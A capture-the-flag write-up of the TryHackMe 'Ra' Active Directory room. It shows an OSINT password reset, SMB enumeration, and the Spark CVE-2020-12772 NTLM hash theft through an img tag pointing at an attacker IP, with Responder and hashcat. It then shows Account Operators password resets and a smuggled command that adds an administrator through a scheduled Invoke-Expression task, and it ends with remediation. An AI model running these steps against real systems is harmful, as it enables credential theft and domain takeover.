# TryHackMe — Ra

**Platform:** TryHackMe
**Difficulty:** Hard
**OS:** Windows Server 2019 (Active Directory)
**Domain:** `windcorp.thm`
**Skills:** OSINT-based security question guessing, SMB enumeration, Spark IM NTLM hash theft (CVE-2020-12772), NTLM relay/capture (Responder), offline hash cracking, `Account Operators` group abuse, scheduled task payload injection

> This writeup redacts credentials, keeping the method visible without handing over the room's flags.

## Summary

Ra is a hard-rated Windows Active Directory room with three distinct flags and a genuinely creative attack chain. A self-service password reset feature can be defeated purely through OSINT — guessing a user's pet name from a profile picture. That account's SMB access exposes an installer for **Spark**, an instant messaging client with a known vulnerability that leaks a target's NTLM hash the moment they click an attacker-sent image link. Cracking that hash grants WinRM access to an account that — critically — belongs to the built-in **Account Operators** group, which can reset other users' passwords. That capability is chained into hijacking a scheduled task that blindly executes the contents of another user's file, ultimately creating a new local Administrator account.

## Enumeration

### Nmap

A typical AD Domain Controller port profile was found (53, 88, 445, 3389, etc.), with the SSL certificate/service banners confirming the domain **`windcorp.thm`** and a second hostname, **`fire.windcorp.thm`** (both added to `/etc/hosts`).

### Website — Password Reset Feature

The company website offered a **self-service password reset** flow based on answering a security question (e.g. "what is your pet's name?"), tied to a selected user account. Browsing the site's staff/support directory revealed a long list of usernames:

```
administrator@windcorp.thm, edward@windcorp.thm, fire@windcorp.thm, luis@windcorp.thm,
organicfish718@fire.windcorp.thm, ... buse@fire.windcorp.thm, Edward@fire.windcorp.thm, ...
```

One entry, **`lilyle`**, had an associated profile picture. Examining it revealed clues toward a pet's name, which was used as the answer to the security question.

## Initial Access

### OSINT-Based Password Reset

Using the guessed pet name as the "security answer" for `lilyle`'s account succeeded, allowing the password to be reset to an attacker-chosen value:

```
lilyle : [REDACTED]
```

### SMB Share Enumeration

```bash
smbmap -u 'lilyle' -p '[REDACTED]' -H windcorp.thm
smbclient //windcorp.thm/Shared -U lilyle --password '[REDACTED]'
```

The `Shared` share contained the first flag, along with installer files for **Spark**, an open-source XMPP instant messaging client:

```
spark_2_8_3.deb
spark_2_8_3.dmg
```

## Lateral Movement — `lilyle` → `buse`

### CVE-2020-12772 — Spark 2.8.3 NTLM Hash Disclosure

Researching this specific version of Spark revealed **CVE-2020-12772**: Spark's chat client automatically pre-fetches/pre-loads image content referenced in messages (e.g. via an `<img>` tag) **without requiring the recipient to click anything** beyond the message simply being displayed. If that image URL points to an attacker-controlled SMB or HTTP listener configured to request NTLM authentication, the victim's client will automatically authenticate — leaking their **NTLM hash** to the attacker.

```bash
sudo dpkg -i spark_2_8_3.deb
```

Spark was launched and logged into as `lilyle`, and a contact, **`BUSE`**, was located.

### Capturing the Hash

**Responder** was started on the attacker machine to listen for and capture incoming NTLM authentication attempts:

```bash
responder -I tun0
```

A message containing an auto-loading image tag, pointing at the attacker's own IP, was sent to `BUSE` via Spark:

```html
<img src="http://<attacker-ip>/a.png">
```

As soon as the message was delivered/displayed, Spark auto-fetched the referenced resource, triggering an NTLM authentication attempt against the attacker's listener. Responder captured `BUSE`'s NTLMv2 hash.

### Cracking and Access

```bash
hashcat -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
```

This recovered the plaintext password:

```
BUSE : [REDACTED]
```

```bash
evil-winrm -i 10.10.174.63 -u buse -p '[REDACTED]'
```

This provided a shell as **`buse`**, and the second flag was retrieved.

## Privilege Escalation

### Discovering Account Operators Membership

WinPEAS was uploaded (via Evil-WinRM's `upload` feature) and run for further enumeration. It — along with a direct check — revealed that `buse` belonged to the built-in **`Account Operators`** group:

```cmd
whoami /groups
```

`Account Operators` is a frequently overlooked, but genuinely dangerous, built-in AD group: its members can create and **modify most non-protected user accounts**, including resetting their passwords — effectively a limited but powerful administrative capability.

### Finding the Scheduled Task

Browsing `C:\`, a `scripts` directory was found containing `checkserver.ps1`, which appeared to run on a recurring schedule (akin to a cron job). Reading its contents revealed that it reads the file `C:\users\brittanycr\hosts.txt` and passes its content directly to `Invoke-Expression` — meaning **whatever is written into that file gets executed** on the script's next run, under whatever privileges the scheduled task itself runs with (here, effectively Administrator-equivalent, since it operates across other users' profiles).

The `hosts.txt` file itself, however, was not writable by `buse` directly.

### Abusing Account Operators to Reach the File

Since `buse` could reset the password of other (non-protected) domain accounts via Account Operators membership, `brittanycr`'s account — the owner of the targeted file — was targeted directly:

```cmd
net user brittanycr Password123 /domain
```

With the password now known, SMB access (rather than WinRM, which didn't work for this account) was used to retrieve the file:

```bash
smbclient //windcorp.thm/Users -U brittanycr --password Password123
get hosts.txt
```

### Payload Injection

`hosts.txt` was modified to include a malicious command chain that creates a new user and adds them directly to the local Administrators group:

```
;net user ilord Password1234! /add;net localgroup Administrators ilord /add
```

The modified file was uploaded back to the same share location:

```
put hosts.txt
```

After waiting for the scheduled task's next run (which executes the file's content via `Invoke-Expression` under its own elevated context), the new account was created with administrative rights:

```bash
evil-winrm -i 10.10.174.63 -u ilord -p 'Password1234!'
```

The third and final flag was retrieved from the Administrator's desktop, confirming full compromise.

## Key Takeaways & Remediation

| Vulnerability | Root Cause | Fix |
|---|---|---|
| OSINT-defeatable password reset (security questions) | "Secret" security question answers (pet names) were discoverable from publicly visible profile pictures/content | Avoid using guessable, OSINT-discoverable information as a sole password reset factor; use stronger verification (e.g. email/SMS-based tokens, or MFA) instead of security questions |
| CVE-2020-12772 (Spark NTLM hash disclosure) | Spark auto-loads referenced image content without user interaction, allowing attacker-controlled URLs to trigger NTLM authentication leakage | Patch/upgrade or retire Spark; disable automatic image pre-loading in any chat client; block outbound SMB/NTLM authentication to untrusted external hosts at the network/firewall level |
| Weak, crackable password | `BUSE`'s NTLM hash was crackable against a common wordlist | Enforce strong, unique passwords resistant to dictionary attacks |
| `Account Operators` group over-privilege | A standard user's membership in this built-in group allowed resetting other users' passwords | Apply least privilege; avoid using `Account Operators` for day-to-day accounts, and audit its membership regularly, as it is a well-known (if underappreciated) privilege escalation path in AD |
| Unsafe `Invoke-Expression` on user-writable file content | A scheduled task blindly executed the contents of another user's file as code | Never pass externally-influenced file content to `Invoke-Expression` or similar "eval"-style constructs; if dynamic configuration is truly needed, validate and strictly whitelist what can be specified, and ensure the file is not writable by any account other than the one it runs as |

## Tools Used

- `nmap` — port/service scanning
- Web browser — OSINT reconnaissance and password reset exploitation
- `smbmap` / `smbclient` — SMB share enumeration
- Spark IM client — CVE-2020-12772 exploitation delivery mechanism
- Responder — NTLM hash capture
- Hashcat — offline hash cracking
- `evil-winrm` — WinRM-based remote access
- WinPEAS — Windows privilege escalation enumeration
- Native AD tools (`net user`, `net localgroup`) — Account Operators abuse and payload injection
